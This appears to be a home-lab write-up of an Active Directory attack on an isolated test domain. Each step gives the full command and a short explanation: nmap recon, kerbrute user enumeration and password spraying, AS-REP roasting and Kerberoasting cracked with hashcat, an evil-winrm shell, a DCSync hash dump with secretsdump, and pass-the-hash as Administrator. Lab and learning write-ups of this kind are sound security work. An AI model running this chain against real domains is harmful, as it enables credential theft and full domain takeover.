# My Active Directory Attack

A full attack on a small AD lab I built at home: one Windows domain controller
(`lab.local`, 192.168.56.10) and a Linux attacker box (192.168.56.20) on an isolated
network. Every password here is a weak lab value I set on purpose.

Hashes in the screenshots are blurred.

## Attack path

1. Recon: scan the DC and list the valid users.
2. Initial Access: AS-REP roast one account, spray a reused password.
3. Kerberoasting: pull the service tickets and crack them.
4. Remote shell: get a shell on the DC with evil-winrm.
5. Domain takeover: a normal user's DCSync rights dump every hash, then log in as Administrator.

## 1. Recon

Scan the DC, then list which usernames are real (no password needed).

```
nmap -Pn -sV -p 53,88,135,139,389,445,464,636,3268,3389 192.168.56.10
```

> **What:** Scans the listed ports on the DC and reports the service and version on each.
> **Why:** The open AD ports (Kerberos 88, LDAP 389, SMB 445) confirm it is a domain controller. Port 88 is the giveaway, because only a DC hands out Kerberos tickets, so I know the box is worth attacking.

![nmap](screenshots/phase1/01-nmap.png)

`users.txt` below is just a plain list of likely usernames, one per line.

```
kerbrute userenum -d lab.local --dc 192.168.56.10 users.txt
```

> **What:** Asks Kerberos which of my guessed usernames actually exist, with no password.
> **Why:** It is quiet and fast, and gives me a real account list to target instead of guessing blind.

![userenum](screenshots/phase1/02-userenum.png)

## 2. Initial Access (AS-REP roast and spray)

mturner had Kerberos pre-auth off, so I got a crackable hash with no password, and cracked it.

```
GetNPUsers.py lab.local/ -usersfile users.txt -no-pass -dc-ip 192.168.56.10 -format hashcat -outputfile asrep.hash
```

> **What:** Requests login data for any account that has Kerberos pre-auth turned off and saves the hash.
> **Why:** It needs zero credentials, so it is the cheapest way to get a first crackable hash.

![asrep roast](screenshots/phase2/01-asrep-roast.png)

```
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
```

> **What:** Cracks the AS-REP hash offline against the rockyou wordlist.
> **Why:** Mode 18200 is the AS-REP format, and cracking offline makes no noise on the DC.

![asrep crack](screenshots/phase2/02-asrep-crack.png)

Then one sprayed password hit two accounts (jsmith and bwilson).

```
kerbrute passwordspray -d lab.local --dc 192.168.56.10 users.txt 'Autumn2025!'
```

> **What:** Tries one password against every user at once.
> **Why:** One guess per account avoids lockouts and still catches weak or reused passwords.

![spray](screenshots/phase2/03-spray.png)

## 3. Kerberoasting

As jsmith, pull the service-account tickets and crack them offline.

```
GetUserSPNs.py lab.local/jsmith:'Autumn2025!' -dc-ip 192.168.56.10 -request -outputfile kerb.hash
```

> **What:** As a normal user, requests the service account tickets and saves their hashes.
> **Why:** Any authenticated user can do this, so a low account turns into service account hashes to crack.

![kerberoast](screenshots/phase3/01-kerberoast.png)

```
hashcat -m 13100 kerb.hash /usr/share/wordlists/rockyou.txt
```

> **What:** Cracks the Kerberoast (service ticket) hashes offline against rockyou.
> **Why:** Mode 13100 is the Kerberoast format, and weak service passwords fall in seconds.

![kerb crack](screenshots/phase3/02-kerb-crack.png)

## 4. Shell on the DC

svc_web is in Remote Management Users, so its password gives a remote shell on the DC.

```
evil-winrm -i 192.168.56.10 -u svc_web -p 'Password1'
```

> **What:** Opens a remote PowerShell on the DC using a cracked account.
> **Why:** svc_web is in Remote Management Users, so this gives real command execution on the target.

![evil-winrm](screenshots/phase4/01-evil-winrm.png)

## 5. Domain takeover (DCSync and pass-the-hash)

mturner's group had DCSync rights, so as a normal user I dumped every hash, then logged in
as Administrator with just the hash.

```
secretsdump.py lab.local/mturner:'Monkey1'@192.168.56.10 -just-dc
```

> **What:** Uses replication (DCSync) to copy every account's password hash from the DC.
> **Why:** mturner's group has DCSync rights, so a normal user can pull Administrator and krbtgt without being admin.

![dcsync](screenshots/phase5/01-dcsync.png)

```
evil-winrm -i 192.168.56.10 -u Administrator -H <ADMIN_NT_HASH>
```

> **What:** Logs in as Administrator using the stolen NT hash instead of a password.
> **Why:** The hash alone authenticates (pass-the-hash), which gives full control of the domain.

![admin](screenshots/phase5/02-pth-admin.png)

We got it!
